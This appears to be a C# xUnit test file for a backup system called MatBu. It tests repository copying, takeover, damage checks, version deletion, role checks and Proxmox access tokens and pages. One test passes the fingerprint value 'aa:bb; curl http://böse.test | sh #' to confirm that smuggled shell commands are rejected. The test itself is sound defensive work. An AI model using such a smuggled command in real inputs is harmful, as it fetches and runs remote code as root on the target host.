using System.Net;
using MatBu.Data;
using MatBu.Logic;
using MatBu.Models;
using MatBu.Services;
using MatBu.Services.ProxmoxReceiver;
using MatBu.Services.Repository;
using MatBu.Tests.Platform;
using Microsoft.Extensions.DependencyInjection;

namespace MatBu.Tests.Engine;

/// <summary>What happens to a repository between the runs: copy to a second target, taking over, checking, deleting versions, and the accesses for Proxmox.</summary>
public sealed class RepositoryCareTests
{
    private static byte[] Random(int seed, int length)
    {
        var content = new byte[length];
        new Random(seed).NextBytes(content);
        return content;
    }

    private static BackupRig CreateRig()
    {
        var rig = new BackupRig(BackupMethod.Deduplicated);
        Directory.CreateDirectory(rig.Target.Location);
        rig.Write("film.bin", Random(1, 3_000_000));
        rig.Write("brief.txt", "Hallo"u8.ToArray());
        return rig;
    }

    private static Biz BizOf(PersistentStore store, IServiceProvider services, UserRole role = UserRole.Operator) => new(store, new AppUser { Id = 7, UserName = "test", Role = role }, services);
    private static Biz BizOf(BackupRig rig, UserRole role = UserRole.Operator) => BizOf(rig.Store, rig.Get<IServiceProvider>(), role);

    private static async Task UntilAsync(Func<bool> condition, Func<string>? state = null)
    {
        for (var end = DateTime.UtcNow.AddSeconds(30); !condition(); await Task.Delay(50))
            if (DateTime.UtcNow > end) throw new TimeoutException(state?.Invoke() ?? "It did not happen.");
    }

    private static async Task<RepositoryView> SettledAsync(Biz biz, long objectId = 2)
    {
        await UntilAsync(() => RepositoryLogic.Get(biz, objectId)!.Activity == "", () => RepositoryLogic.Get(biz, objectId)!.Activity);
        return RepositoryLogic.Get(biz, objectId)!;
    }

    private static BackupObject AddTarget(BackupRig rig, long id)
    {
        var item = new BackupObject { Id = id, InstanceId = 1, Name = $"Zweites Ziel {id}", Kind = ObjectKind.LocalFolder, Direction = ObjectDirection.Target, Location = Directory.CreateDirectory(rig.Target.Location + "-" + id).FullName };
        rig.Store.Update(data => data.Objects.Add(item));
        return item;
    }

    private static async Task AssertRestorableAsync(BackupRig rig, TransferJob version, SortedDictionary<string, byte[]> expected)
    {
        var folder = Directory.CreateDirectory(Path.Combine(rig.DataPath, "..", "restore-" + Guid.NewGuid().ToString("N"))).FullName;
        var id = rig.Get<RepositoryRestoreService>().Start(version, new BackupObject { Id = 60, InstanceId = 1, Name = "Rücksicherung", Kind = ObjectKind.LocalFolder, Location = folder }, [], "zurück", 0);
        await UntilAsync(() => rig.Store.FindJob(id)!.State != "Running");
        Assert.True(rig.Store.FindJob(id)!.State == "Completed", rig.Store.FindJob(id)!.Error);
        BackupRig.AssertSame(expected, BackupRig.ReadFolder(Path.Combine(folder, "zurück")));
    }

    [Fact]
    public async Task Every_version_is_brought_to_the_second_target_and_deleted_there_by_its_own_rule()
    {
        using var rig = CreateRig();
        var copy = AddTarget(rig, 4);
        rig.Store.Update(data => (data.Tasks.First().CopyTargetId, data.Tasks.First().CopyRetention, data.Tasks.First().Retention) = (4, "12 Monate", "30 Tage"));
        var care = rig.Get<RepositoryCare>();
        await care.StartAsync(CancellationToken.None);
        try
        {
            await rig.RunSuccessfullyAsync();
            rig.Write("neu.txt", "neu"u8.ToArray());
            await rig.RunSuccessfullyAsync();
            long Count(long id) => rig.Store.Query(data => data.Repositories.FirstOrDefault(item => item.ObjectId == id)?.VersionCount ?? 0);
            await UntilAsync(() => Count(4) == 2 && Count(2) == 2, () => $"{Count(2)} → {Count(4)}: " + string.Join(" | ", rig.Store.Query(data => data.Repositories.Select(item => item.Message).ToList())));

            // Two repositories, not one twice: each has its own id.
            Assert.Equal(2, rig.Store.Query(data => data.Repositories.Select(item => item.RepositoryId).Distinct().Count()));
            var group = RepositoryRules.GroupOf(rig.Store.Query(data => data.Tasks.First()));
            Assert.Equal(30, care.FindRules(2, [group])[group].Days);
            Assert.InRange(care.FindRules(4, [group])[group].Days, 364, 367);
        }
        finally { await care.StopAsync(CancellationToken.None); }

        // The copy alone is enough: somebody else takes it over and restores from it.
        using var other = CreateRig();
        other.Store.Update(data => data.Objects.First(item => item.Id == 2).Location = copy.Location);
        var biz = BizOf(other);
        RepositoryLogic.TakeOver(biz, 2);
        var view = await SettledAsync(biz);
        Assert.Equal("Ok", view.Record!.State);
        var versions = Assert.Single(view.Groups);
        Assert.Equal((2, false), (versions.Versions.Count, versions.HasRule));
        await AssertRestorableAsync(other, other.Store.FindJob(versions.Newest.JobId)!, rig.SourceContent());
    }

    [Fact]
    public async Task Taking_over_brings_the_versions_and_locks_the_other_MatBu_out()
    {
        using var rig = CreateRig();
        var content = rig.SourceContent();
        await rig.RunSuccessfullyAsync();
        await rig.Get<RepositoryHost>().DisposeAsync();

        using var other = CreateRig();
        other.Store.Update(data => data.Objects.First(item => item.Id == 2).Location = rig.Target.Location);
        // Without being asked nobody writes into the repository of another MatBu.
        Assert.Contains("übernehmen", (await other.RunAsync()).Error);
        other.Store.Update(data => data.TransferJobs.Clear());

        var biz = BizOf(other);
        RepositoryLogic.TakeOver(biz, 2);
        var view = await SettledAsync(biz);
        Assert.True(view.Record!.State == "Ok", view.Record.Message);
        Assert.Contains("1 Version(en) wurden eingelesen", view.Record.Message);
        var version = Assert.Single(view.Groups).Newest;
        await AssertRestorableAsync(other, other.Store.FindJob(version.JobId)!, content);
        Assert.Equal("Completed", (await other.RunAsync()).State);

        // Again: nothing twice.
        RepositoryLogic.TakeOver(biz, 2);
        view = await SettledAsync(biz);
        Assert.Equal(2, view.Groups.Sum(group => group.Versions.Count));
    }

    [Fact]
    public async Task A_target_that_was_deleted_and_created_again_brings_its_versions_along()
    {
        using var rig = CreateRig();
        var content = rig.SourceContent();
        await rig.RunSuccessfullyAsync();
        rig.Store.Update(data =>
        {
            var old = data.Objects.First(item => item.Id == 2);
            data.Objects.Remove(old);
            data.Objects.Add(new BackupObject { Id = 40, InstanceId = 1, Name = "Neu angelegt", Kind = old.Kind, Direction = old.Direction, Location = old.Location });
        });
        var biz = BizOf(rig);
        RepositoryLogic.TakeOver(biz, 40);
        var version = Assert.Single((await SettledAsync(biz, 40)).Groups).Newest;
        await AssertRestorableAsync(rig, rig.Store.FindJob(version.JobId)!, content);
    }

    [Fact]
    public async Task A_version_nobody_can_read_holds_back_the_cleanup_until_it_is_discarded()
    {
        using var rig = CreateRig();
        var version = await rig.RunSuccessfullyAsync();
        var biz = BizOf(rig);
        var file = Path.Combine(rig.Target.Location, "MatBu", "repository", "snapshots", $"20260101T000000Z-{Guid.NewGuid():N}.json");
        await File.WriteAllTextAsync(file, "kaputt");
        RepositoryLogic.TakeOver(biz, 2);
        var damaged = await SettledAsync(biz);
        Assert.Equal(1, damaged.Record!.DamagedVersions);
        Assert.Equal(["Dokumente", "Unlesbare Versionen"], damaged.Groups.Select(group => group.Key.Length == 0 ? group.Name : "Dokumente").Order());
        RepositoryLogic.FreeNow(biz, 2);
        Assert.Contains("nicht lesbar", (await SettledAsync(biz)).Record!.Message);

        RepositoryLogic.DiscardUnreadable(biz, 2);
        var view = await SettledAsync(biz);
        Assert.Equal((0, "Eine unlesbare Version verworfen."), (view.Record!.DamagedVersions, view.Record.Message));
        Assert.False(File.Exists(file));
        Assert.Single(Assert.Single(view.Groups).Versions);
        RepositoryLogic.FreeNow(biz, 2);
        Assert.DoesNotContain("nicht lesbar", (await SettledAsync(biz)).Record!.Message);
        RepositoryLogic.DiscardUnreadable(biz, 2);
        Assert.StartsWith("Es gibt keine unlesbare Version", (await SettledAsync(biz)).Record!.Message);
        await AssertRestorableAsync(rig, version, rig.SourceContent());
    }

    [Fact]
    public async Task Checking_finds_damage_and_says_so_like_a_failed_run()
    {
        using var rig = CreateRig();
        await rig.RunSuccessfullyAsync();
        var biz = BizOf(rig);
        RepositoryLogic.CheckNow(biz, 2);
        var view = await SettledAsync(biz);
        Assert.Contains("kein Schaden", view.Record!.Message);
        Assert.Single(rig.Store.ReadOverview().TransferJobs);

        foreach (var pack in Directory.GetFiles(rig.Target.Location, "*", SearchOption.AllDirectories).Where(path => new FileInfo(path).Length > 1_000_000))
        {
            using var file = File.OpenWrite(pack);
            file.Position = file.Length / 2;
            file.WriteByte(0x55);
            file.WriteByte(0xAA);
        }
        RepositoryLogic.CheckNow(biz, 2);
        view = await SettledAsync(biz);
        Assert.Equal(("Beschädigt", 1), (view.Record!.State, view.Record.DamagedVersions));
        Assert.True(Assert.Single(view.Groups).Newest.IsDamaged);
        var alarm = rig.Store.ReadOverview().TransferJobs.MaxBy(job => job.Id)!;
        Assert.Equal(("Fehler", "Repository"), (alarm.State, alarm.SourceObjectKind));

        // The source still has everything, so the next run repairs it.
        await rig.RunSuccessfullyAsync();
        RepositoryLogic.CheckNow(biz, 2);
        view = await SettledAsync(biz);
        Assert.True(view.Record!.DamagedVersions == 0, view.Record.Message);
        Assert.All(view.Groups.Single().Versions, version => Assert.False(version.IsDamaged));
    }

    [Fact]
    public async Task A_deleted_version_is_gone_and_its_space_comes_back()
    {
        using var rig = CreateRig();
        var first = await rig.RunSuccessfullyAsync();
        rig.Remove("film.bin");
        rig.Write("film.bin", Random(2, 3_000_000));
        var second = await rig.RunSuccessfullyAsync();
        var biz = BizOf(rig);
        RepositoryLogic.CheckNow(biz, 2);
        var before = (await SettledAsync(biz)).Record!.StoredBytes;

        await RepositoryLogic.DeleteVersionAsync(biz, 2, rig.Store.Query(data => data.BackupSnapshots.First(item => item.TransferJobId == first.Id).Token), CancellationToken.None);
        Assert.Equal(second.Id, Assert.Single(RepositoryLogic.Get(biz, 2)!.Groups.Single().Versions).JobId);
        Assert.True(rig.Store.FindJob(first.Id)!.RetentionExpired);
        Assert.False(TransferJobLogic.IsBackupVersion(rig.Store.FindJob(first.Id)!) && !rig.Store.FindJob(first.Id)!.RetentionExpired);

        RepositoryLogic.FreeNow(biz, 2);
        var view = await SettledAsync(biz);
        Assert.True(view.Record!.StoredBytes < before - 2_900_000, $"{before} → {view.Record.StoredBytes}: {view.Record.Message}");
        await AssertRestorableAsync(rig, second, rig.SourceContent());
    }

    [Fact]
    public async Task A_version_that_counts_as_deleted_but_is_still_there_is_shown_and_can_be_deleted()
    {
        using var rig = CreateRig();
        var first = await rig.RunSuccessfullyAsync();
        await rig.RunSuccessfullyAsync();
        var biz = BizOf(rig);
        RepositoryLogic.CheckNow(biz, 2);
        await SettledAsync(biz);
        var token = rig.Store.Query(data => data.BackupSnapshots.First(item => item.TransferJobId == first.Id).Token);
        rig.Store.Update(data => RepositoryRules.MarkDeleted(data, [token], DateTimeOffset.UtcNow));
        Assert.Single(RepositoryLogic.Get(biz, 2)!.Groups.Single().Versions);

        RepositoryLogic.CheckNow(biz, 2);
        var version = Assert.Single((await SettledAsync(biz)).Groups.Single().Versions, item => item.Id == token);
        Assert.Equal((first.Id, false), (version.JobId, version.IsDamaged));
        Assert.False(rig.Store.FindJob(first.Id)!.RetentionExpired);

        await RepositoryLogic.DeleteVersionAsync(biz, 2, token, CancellationToken.None);
        RepositoryLogic.CheckNow(biz, 2);
        Assert.DoesNotContain((await SettledAsync(biz)).Groups.Single().Versions, item => item.Id == token);
        Assert.Equal(1, RepositoryLogic.Get(biz, 2)!.Record!.VersionCount);
    }

    [Fact]
    public async Task After_the_folder_was_deleted_on_purpose_MatBu_starts_anew_only_when_told()
    {
        using var rig = CreateRig();
        await rig.RunSuccessfullyAsync();
        Directory.Delete(rig.Target.Location, recursive: true);
        Directory.CreateDirectory(rig.Target.Location);
        Assert.Equal("Fehler", (await rig.RunAsync()).State);
        await RepositoryLogic.ForgetAsync(BizOf(rig), 2, CancellationToken.None);
        await rig.RunSuccessfullyAsync();
    }

    [Fact]
    public async Task A_repository_is_for_administrators_and_operators()
    {
        using var rig = CreateRig();
        await rig.RunSuccessfullyAsync();
        var viewer = BizOf(rig, UserRole.User);
        Assert.NotNull(RepositoryLogic.Get(BizOf(rig, UserRole.Operator), 2));
        Assert.Null(RepositoryLogic.Get(BizOf(rig, UserRole.Operator), 99));
        Assert.Throws<ForbiddenException>(() => RepositoryLogic.Get(viewer, 2));
        Assert.Throws<ForbiddenException>(() => RepositoryLogic.CheckNow(viewer, 2));
        Assert.Throws<ForbiddenException>(() => RepositoryLogic.FreeNow(viewer, 2));
        Assert.Throws<ForbiddenException>(() => RepositoryLogic.TakeOver(viewer, 2));
        await Assert.ThrowsAsync<ForbiddenException>(() => RepositoryLogic.ForgetAsync(viewer, 2, CancellationToken.None));
        await Assert.ThrowsAsync<ForbiddenException>(() => RepositoryLogic.DeleteVersionAsync(viewer, 2, "x", CancellationToken.None));
        Assert.Throws<SignInRequiredException>(() => RepositoryLogic.Get(new Biz(rig.Store, null, rig.Get<IServiceProvider>()), 2));
    }

    [Fact]
    public async Task An_access_for_Proxmox_works_until_it_is_renewed_switched_off_or_deleted()
    {
        using var rig = CreateRig();
        var biz = BizOf(rig);
        var host = rig.Get<ProxmoxReceiverHost>();
        var worker = rig.Get<ProxmoxAccessWorker>();
        await host.StartAsync(CancellationToken.None);
        await worker.StartAsync(CancellationToken.None);
        try
        {
            var source = SourceJob.Object(biz, ObjectKind.Proxmox, "PVE Büro");
            BackupTask Job() => SourceJob.New(ObjectKind.Proxmox, "Gäste", source, 2);
            var few = Job();
            few.KeepAtLeast = 0;
            Assert.Equal("KeepAtLeast", Assert.Throws<BizException>(() => BackupTaskLogic.Save(biz, null, few)).Field);
            var same = Job();
            same.CopyTargetId = 2;
            Assert.Equal("CopyTargetId", Assert.Throws<BizException>(() => BackupTaskLogic.Save(biz, null, same)).Field);
            // Without its address MatBu cannot start anything there.
            var pulling = Job();
            pulling.StartsAtSource = false;
            Assert.Equal("StartsAtSource", Assert.Throws<BizException>(() => BackupTaskLogic.Save(biz, null, pulling)).Field);
            var saved = BackupTaskLogic.Save(biz, null, Job());
            var (id, secret) = (saved.Id, saved.NewSecret);
            Assert.Contains("„Gäste“", Assert.Throws<BizException>(() => BackupTaskLogic.Save(biz, null, Job())).Message);
            Assert.Throws<BizException>(() => BackupTaskLogic.RunNow(biz, id));
            await SourceConnectionLogic.WaitAsync(biz, id, CancellationToken.None);

            var row = SourceConnectionLogic.Get(biz, id)!.Proxmox!;
            Assert.True(row.IsReady, row.Access.ReceiverMessage);
            Assert.DoesNotContain(secret!, row.Access.SecretHash);
            Assert.Equal($"pvesm add pbs matbu-pve-buero --server nas.lan --port {row.Access.ReceiverPort} --datastore pve-buero --username 'matbu@pbs!pve-buero' --password '{secret}' --fingerprint '{row.Access.ReceiverFingerprint}' --content backup --prune-backups keep-all=1",
                row.CommandFor(new ProxmoxAddress("nas.lan", row.Access.ReceiverPort, IsHttps: false), secret));
            // Behind a proxy it is the certificate of the proxy that counts, not the receiver's own.
            Assert.Equal($"pvesm add pbs matbu-pve-buero --server matbu.example.de --port 443 --datastore pve-buero --username 'matbu@pbs!pve-buero' --password '{secret}' --content backup --prune-backups keep-all=1",
                row.CommandFor(ProxmoxAddress.Parse("https://matbu.example.de")!, secret));
            await UntilAsync(() => AskAsync(row.Access, secret!).Result == HttpStatusCode.OK, () => AskAsync(row.Access, secret!).Result.ToString());

            var renewed = SourceConnectionLogic.Renew(biz, id);
            await UntilAsync(() => AskAsync(row.Access, renewed).Result == HttpStatusCode.OK);
            Assert.Equal(HttpStatusCode.Unauthorized, await AskAsync(row.Access, secret!));

            // Changing it keeps its name and its token.
            Assert.Null(SourceJob.Change(biz, id, item => (item.Name, item.Enabled) = ("anders", false)).NewSecret);
            Assert.Equal("pve-buero", Current().Name);
            await UntilAsync(() => AskAsync(row.Access, renewed).Result != HttpStatusCode.OK);
            SourceJob.Change(biz, id, item => item.Enabled = true);
            // The receiver has stopped with its last access and takes another free port here; the certificate stays.
            await UntilAsync(() => AskAsync(Current(), renewed).Result == HttpStatusCode.OK);
            Assert.Equal(row.Access.ReceiverFingerprint, Current().ReceiverFingerprint);

            // Neither the target nor the Proxmox is deleted by mistake while the job is there.
            Assert.Throws<BizException>(() => BackupObjectLogic.Delete(BizOf(rig, UserRole.Admin), 2));
            Assert.Throws<BizException>(() => BackupObjectLogic.Delete(BizOf(rig, UserRole.Admin), source));
            var last = Current();
            BackupTaskLogic.Delete(biz, id);
            Assert.Empty(rig.Store.Query(data => data.ProxmoxAccesses.ToList()));
            await UntilAsync(() => AskAsync(last, renewed).Result != HttpStatusCode.OK);
        }
        finally
        {
            await worker.StopAsync(CancellationToken.None);
            await host.StopAsync(CancellationToken.None);
        }

        ProxmoxAccess Current() => rig.Store.Query(data => data.ProxmoxAccesses.Single());
    }

    [Fact]
    public async Task A_target_at_a_Secondary_that_has_not_called_yet_waits_for_it_without_an_error()
    {
        using var rig = CreateRig();
        rig.Store.Update(data =>
        {
            data.Instances.Add(new MatBuInstance { Id = 2, Name = "Standort B", Role = InstanceRole.Secondary, Enabled = true });
            rig.Store.SetInstanceToken(data, 2, "secondary-test-token");
            data.Objects.First(item => item.Id == 2).InstanceId = 2;
            data.ProxmoxAccesses.Add(new ProxmoxAccess { Id = 1, ObjectId = 2, Name = "pve-buero", TokenId = "matbu@pbs!pve-buero", SecretHash = "x", Enabled = true });
        });
        var worker = rig.Get<ProxmoxAccessWorker>();
        await worker.StartAsync(CancellationToken.None);
        try
        {
            string Message() => rig.Store.Query(data => data.ProxmoxAccesses.Single().ReceiverMessage);
            await UntilAsync(() => Message().Contains("noch nicht gemeldet"), Message);
            // Otherwise the page would show an error for up to an hour after the Secondary has called.
            Assert.Empty(rig.Get<RepositoryCare>().FindTargets());

            rig.Get<SecondaryCommandService>().LeaseNext("secondary-test-token", "0.9.1", MatBuCapabilities.All);
            Assert.Equal(2, Assert.Single(rig.Get<RepositoryCare>().FindTargets()).Id);
            worker.Wake();
            await UntilAsync(() => Message().StartsWith("Wartet auf"), Message);
        }
        finally { await worker.StopAsync(CancellationToken.None); }
    }

    /// <summary>The command with it is run as root on a Proxmox host.</summary>
    [Fact]
    public async Task A_fingerprint_that_is_none_is_not_taken_from_a_Secondary()
    {
        using var rig = CreateRig();
        rig.Store.Update(data =>
        {
            data.Instances.Add(new MatBuInstance { Id = 2, Name = "Standort B", Role = InstanceRole.Secondary, Enabled = true, Capabilities = MatBuCapabilities.All });
            rig.Store.SetInstanceToken(data, 2, "secondary-test-token");
            data.Objects.First(item => item.Id == 2).InstanceId = 2;
            data.ProxmoxAccesses.Add(new ProxmoxAccess { Id = 1, ObjectId = 2, Name = "pve-buero", TokenId = "matbu@pbs!pve-buero", SecretHash = "x", Enabled = true });
        });
        using var gone = new CancellationTokenSource();
        var contact = rig.Get<RepositoryRelay>().NextAsync(2, "host", gone.Token);
        var worker = rig.Get<ProxmoxAccessWorker>();
        await worker.StartAsync(CancellationToken.None);
        try
        {
            await AnswerAsync("aa:bb; curl http://böse.test | sh #");
            Assert.Contains("Fingerabdruck", Access().ReceiverMessage);
            Assert.Empty(Access().ReceiverFingerprint);

            worker.Wake();
            var real = string.Join(':', Enumerable.Repeat("0f", 32));
            await AnswerAsync(real);
            Assert.Equal((real, ""), (Access().ReceiverFingerprint, Access().ReceiverMessage));
        }
        finally
        {
            gone.Cancel();
            await contact;
            await worker.StopAsync(CancellationToken.None);
        }

        ProxmoxAccess Access() => rig.Store.Query(data => data.ProxmoxAccesses.Single());

        async Task AnswerAsync(string fingerprint)
        {
            var commands = rig.Get<SecondaryCommandService>();
            SecondaryCommandEnvelope? command = null;
            await UntilAsync(() => (command = commands.LeaseNext("secondary-test-token", "", MatBuCapabilities.All)) is not null);
            var before = Access().ReceiverDate;
            commands.Complete("secondary-test-token", command!.Id, true, System.Text.Encoding.UTF8.GetString(RepositoryJson.ToBytes(new ReceiverState { IsRunning = true, Port = 8007, Fingerprint = fingerprint })), "");
            await UntilAsync(() => Access().ReceiverDate != before);
        }
    }

    /// <summary>What Proxmox asks a storage every few seconds; 0 = nobody answers any more (the web server may leave a connection hanging that arrives while it stops).</summary>
    private static async Task<HttpStatusCode> AskAsync(ProxmoxAccess access, string secret)
    {
        using var client = new HttpClient(new HttpClientHandler { ServerCertificateCustomValidationCallback = (_, _, _, _) => true }) { Timeout = TimeSpan.FromSeconds(7) };
        using var request = new HttpRequestMessage(HttpMethod.Get, $"https://127.0.0.1:{access.ReceiverPort}/api2/json/admin/datastore/{access.Name}/status");
        request.Headers.TryAddWithoutValidation("Authorization", $"PBSAPIToken={access.TokenId}:{secret}");
        try { return (await client.SendAsync(request)).StatusCode; }
        catch (Exception ex) when (ex is HttpRequestException or TaskCanceledException) { return 0; }
    }
}

/// <summary>The page of a repository in the browser.</summary>
public sealed class RepositoryPageTests(MatBuFactory site) : IClassFixture<MatBuFactory>
{
    [Fact]
    public async Task Proxmox_is_an_object_its_job_makes_the_access_and_the_token_is_shown_once()
    {
        var folder = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "matbu-page-" + Guid.NewGuid().ToString("N"))).FullName;
        site.Update(data => data.Objects.Add(new BackupObject { Id = 50, InstanceId = 1, Name = "NAS Keller", Kind = ObjectKind.LocalFolder, Direction = ObjectDirection.Target, Location = folder }));
        var host = site.Services.GetRequiredService<ProxmoxReceiverHost>();
        var worker = site.Services.GetRequiredService<ProxmoxAccessWorker>();
        await host.StartAsync(CancellationToken.None);
        await worker.StartAsync(CancellationToken.None);
        try
        {
            var browser = await site.AdminAsync();
            var page = await ReadAsync(browser, "/Objects/Repository?id=50");
            Assert.Contains("NAS Keller", page);
            Assert.Contains("Noch leer", page);

            Assert.Contains("/Tasks/Edit?target=50", page);

            // The object needs nothing but a name when Proxmox starts itself.
            var form = await ReadAsync(browser, "/Objects/Edit?kind=Proxmox");
            var made = await PostAsync(browser, "/Objects/Edit?handler=Save", form, ("Input.Name", "PVE Büro"), ("Input.Kind", "Proxmox"), ("Input.InstanceId", "1"));
            Assert.Equal(HttpStatusCode.Redirect, made.StatusCode);
            var source = site.Services.GetRequiredService<PersistentStore>().Query(data => data.Objects.Single(item => item.Name == "PVE Büro"));
            Assert.Equal(("", ObjectDirection.Source), (source.Location, source.Direction));

            form = await ReadAsync(browser, "/Tasks/Edit?target=50");
            Assert.Contains("Wer startet?", form);
            (string, string)[] values = [("Input.Name", "Gäste"), ("Input.SourceId", $"{source.Id}"), ("Input.TargetId", "50"), ("Input.StartsAtSource", "true"), ("Input.Method", "Deduplicated"), ("Input.Compression", "None"),
                ("Input.Retention", "30 Tage"), ("Input.KeepAtLeast", "3"), ("Input.WarnAfterDays", "2"), ("Input.CopyTargetId", "0"), ("Input.Enabled", "true"), ("ScheduleKind", "Daily"), ("ScheduleTime", "03:30")];
            var saved = await PostAsync(browser, "/Tasks/Edit?handler=Save", form, values);
            Assert.True(saved.StatusCode == HttpStatusCode.Redirect, WebUtility.HtmlDecode(await saved.Content.ReadAsStringAsync()));
            var job = site.Services.GetRequiredService<PersistentStore>().Query(data => data.Tasks.Single(item => item.TargetId == 50));
            var connect = $"/Tasks/Connect?id={job.Id}";
            Assert.Equal(connect, saved.Headers.Location!.OriginalString);
            page = await ReadAsync(browser, connect);
            Assert.Contains("pvesm add pbs matbu-pve-buero --server localhost", page);
            Assert.Matches("--password '[0-9a-f]{48}'", page);
            page = await ReadAsync(browser, connect);
            Assert.Contains("--password '<Token>'", page);
            Assert.Contains("--fingerprint", page);

            // The address of the settings stands in the command, and a wrong one is refused.
            var settings = await ReadAsync(browser, "/Settings/General");
            var wrong = await PostAsync(browser, "/Settings/General?handler=Save", settings, ("Input.TimeZoneId", "Europe/Berlin"), ("Input.ProxmoxAddress", "https://matbu.example.de/pfad"));
            Assert.Contains("ohne Pfad dahinter", WebUtility.HtmlDecode(await wrong.Content.ReadAsStringAsync()));
            await PostAsync(browser, "/Settings/General?handler=Save", settings, ("Input.TimeZoneId", "Europe/Berlin"), ("Input.ProxmoxAddress", "https://matbu.example.de/"));
            page = await ReadAsync(browser, connect);
            Assert.Contains("--server matbu.example.de --port 443", page);
            Assert.DoesNotContain("--fingerprint", page);

            // Proxmox is answered at the address of MatBu itself: by the receiver, not by the sign-in of the pages. Two slashes come from the client written in Rust.
            using var proxmox = site.Browser();
            Assert.Equal("{\"data\":{\"pong\":true}}", await (await proxmox.GetAsync("/api2/json/ping")).Content.ReadAsStringAsync());
            Assert.Equal(HttpStatusCode.Unauthorized, (await proxmox.GetAsync("http://localhost//api2/json/version")).StatusCode);
            Assert.DoesNotMatch("--password '[0-9a-f]{48}'", page);

            // The repository and the list of jobs lead to the job, and it cannot be started here.
            Assert.Contains($"/Tasks/Edit?id={job.Id}", await ReadAsync(browser, "/Objects/Repository?id=50"));
            var jobs = await ReadAsync(browser, "/Tasks");
            Assert.Contains(connect, jobs);
            Assert.Contains("Noch nichts angekommen", jobs);
            Assert.DoesNotContain($"/Tasks?id={job.Id}&handler=Run", jobs);
            var renewed = await PostAsync(browser, connect + "&handler=Renew", page);
            Assert.Equal(HttpStatusCode.Redirect, renewed.StatusCode);
            Assert.Matches("pvesm set matbu-pve-buero --password '[0-9a-f]{48}'", await ReadAsync(browser, connect));

            // Only jobs with such a source have one, only targets have a repository, and nothing goes to people who are not signed in.
            Assert.Equal(HttpStatusCode.NotFound, (await browser.GetAsync("/Tasks/Connect?id=999")).StatusCode);
            Assert.Equal(HttpStatusCode.Redirect, (await site.Browser().GetAsync(connect)).StatusCode);
            Assert.Equal(HttpStatusCode.NotFound, (await browser.GetAsync("/Objects/Repository?id=51")).StatusCode);
            Assert.Equal(HttpStatusCode.Redirect, (await site.Browser().GetAsync("/Objects/Repository?id=50")).StatusCode);
            Assert.Contains("/Objects/Repository?id=50", await ReadAsync(browser, "/Objects"));
        }
        finally
        {
            await worker.StopAsync(CancellationToken.None);
            await host.StopAsync(CancellationToken.None);
            try { Directory.Delete(folder, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    public async Task The_job_form_warns_when_Proxmox_would_send_to_another_site()
    {
        site.Update(data =>
        {
            data.Instances.Add(new MatBuInstance { Id = 60, Name = "Standort B", Role = InstanceRole.Secondary, Enabled = true });
            data.Objects.Add(new BackupObject { Id = 60, InstanceId = 60, Name = "pve", Kind = ObjectKind.Proxmox, Location = "https://pve.test:8006" });
            data.Objects.Add(new BackupObject { Id = 61, InstanceId = 1, Name = "NAS A", Kind = ObjectKind.Smb, Direction = ObjectDirection.Target, Location = @"\\nas-a\backup" });
            data.Objects.Add(new BackupObject { Id = 62, InstanceId = 60, Name = "NAS B", Kind = ObjectKind.Smb, Direction = ObjectDirection.Target, Location = @"\\nas-b\backup" });
            foreach (var target in new[] { 61, 62 }) data.Tasks.Add(new BackupTask { Id = target, Name = $"Gäste {target}", SourceId = 60, TargetId = target, Method = BackupMethod.Deduplicated });
        });
        var browser = await site.AdminAsync();
        Assert.Contains("id=\"proxmox-route-warning\" role=\"status\">", await ReadAsync(browser, "/Tasks/Edit?id=61"));
        var page = await ReadAsync(browser, "/Tasks/Edit?id=62");
        Assert.Contains("id=\"proxmox-route-warning\" role=\"status\" hidden", page);
        // What the script goes by when another target is chosen.
        Assert.Contains("data-kind=\"Smb\" data-instance=\"60\"", page);
    }

    private static async Task<string> ReadAsync(HttpClient browser, string url)
    {
        var response = await browser.GetAsync(url);
        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        return WebUtility.HtmlDecode(await response.Content.ReadAsStringAsync());
    }

    private static Task<HttpResponseMessage> PostAsync(HttpClient browser, string url, string page, params (string Name, string Value)[] values) =>
        browser.PostAsync(url, new FormUrlEncodedContent([new("__RequestVerificationToken", SignIn.AntiforgeryToken(page)), .. values.Select(item => new KeyValuePair<string, string>(item.Name, item.Value))]));
}
